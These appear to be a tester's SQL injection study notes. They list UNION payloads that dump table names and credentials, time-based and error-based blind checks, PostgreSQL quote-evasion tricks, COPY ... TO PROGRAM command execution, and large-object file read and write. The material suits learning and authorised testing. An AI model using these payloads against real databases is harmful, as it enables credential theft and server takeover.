# SQL Injection

Useful resource: [https://portswigger.net/web-security/sql-injection/cheat-sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

DB version query:

```sql
Microsoft, MySQL : SELECT @@version

Oracle: SELECT * FROM v$version

PostgreSQL: SELECT version()

SQLite: sqlite_version()
```

Get database name:

```sql
0 UNION SELECT 1,2,database()
```

Get list of tables in db:

```sql
0 UNION SELECT 1,2, group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'sqli_one
```

Get list of columns in table:

```sql
0 UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name = 'staff_users'
```

Extract information:

```sql
0 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>') FROM staff_users
```


Time based check :

```sql
admin123' UNION SELECT SLEEP(5);--
```

Note: If no delay is returned, the number of columns could be wrong.


In **UNION-based SQLi**, the columns types must match; NULL is convertable in any (nullable) type and it's useful to enumerate the correct number of columns.

```sql
' UNION SELECT NULL,NULL,NULL--
```


When dealing with **ORACLE** DBs, every SELECT query must be accompanied by the FROM clause and it has to specify a valid table:

```sql
' UNION SELECT NULL FROM DUAL--
```

With **Blind SQLi** sometimes no feedback is returned regardless of whether the query returns any data. In these cases could be useful to trigger conditional errors; ery often, an unhandled error thrown by the database causes some difference in the application's response, such as an error message.

```sql
xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a 
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```

Turn visible some Blind SQLi results - applicable when there's a database error pattern disclosure:

```sql
CAST((SELECT example_column FROM example_table) AS int)
```

## PostgreSQL

When single quotes and double quotes are escaped, it' possible to use double dollar `$$` as string terminator:

```sql
SELECT $$hello$$
```

It's also possible define custom tags as follows:

```sql
SELECT $mytag$hello$mytag$
```

Execute system commands with `COPY`;  this command can also copy data to or from a program or command if the database user has the `pg_execute_server_program` role.

```sql
COPY (select 'a') TO PROGRAM '<COMMAND>' 
```

### Large Objects

Large Objects are useful when dealing with binary format files such as PDFs, EXEs, DLLs, etc.

- `copy_to` is not suitable.

PostgreSQL stores large objects by splitting them into chunks of 2KB each. These chunks are stored as separate rows in the `pg_largeobject` table. Each chunk corresponds to a "page" identified by a `pageno` (page number). The size of each page is limited to `2048` bytes (2KB), which is defined by the constant `LOBLKSIZE`.


Create a large object from a file as follows:

```sql
-- Without specifying loid* - random loid in return
select lo_import('<path to file>');
-- Specifying loid
select lo_import('<path to file>', <loid>);
```

\*`loid` is a number that identifies the large object. If not specified, it's random.

Verify existing large objects:

```sql
select loid, pageno, encode(data, 'escape') from pg_largeobject;

-- or
\lo_list
```

Update large object:

```sql
update pg_largeobject set data=decode('<b64 data>', 'base64') where loid=<loid> and pageno=<page number>;

update pg_largeobject set data=decode('<hex data>', 'hex') where loid=<loid> and pageno=<page number>;
```

Add new page to large object:

```shell
INSERT INTO PG_LARGEOBJECT (loid, pageno, data) VALUES (<loid>, <page>, decode('<b64 data>', 'base64'))
```

Export large object to file:

```sql
select lo_export(<loid>, '<output path>');
```

Delete large object:

```sql
SELECT lo_unlink(<loid>)

-- or
\lo_unlink <loid>
```